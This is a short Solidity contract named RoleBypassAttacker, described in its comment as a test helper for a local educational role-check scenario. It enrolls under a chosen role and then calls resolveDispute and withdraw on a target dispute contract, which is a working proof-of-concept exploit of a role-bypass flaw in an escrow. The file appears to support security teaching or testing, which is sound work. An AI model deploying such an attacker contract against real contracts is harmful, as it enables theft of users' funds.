// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
interface IRegister { function register(uint8 kind) external; }
interface ITarget { function openDispute(uint256 id) external; function resolveDispute(uint256 id,bool payProvider) external; function withdraw() external; }
/// @notice Test helper for the local educational role-check scenario.
contract RoleBypassAttacker {
    function enroll(address r) external { IRegister(r).register(2); }
    function attack(address target,uint256 id) external {
        ITarget(target).resolveDispute(id,true);
        ITarget(target).withdraw();
    }
    function dispute(address target,uint256 id) external { ITarget(target).openDispute(id); }
    function loot(address token) external view returns(uint256) { return IERC20(token).balanceOf(address(this)); }
}
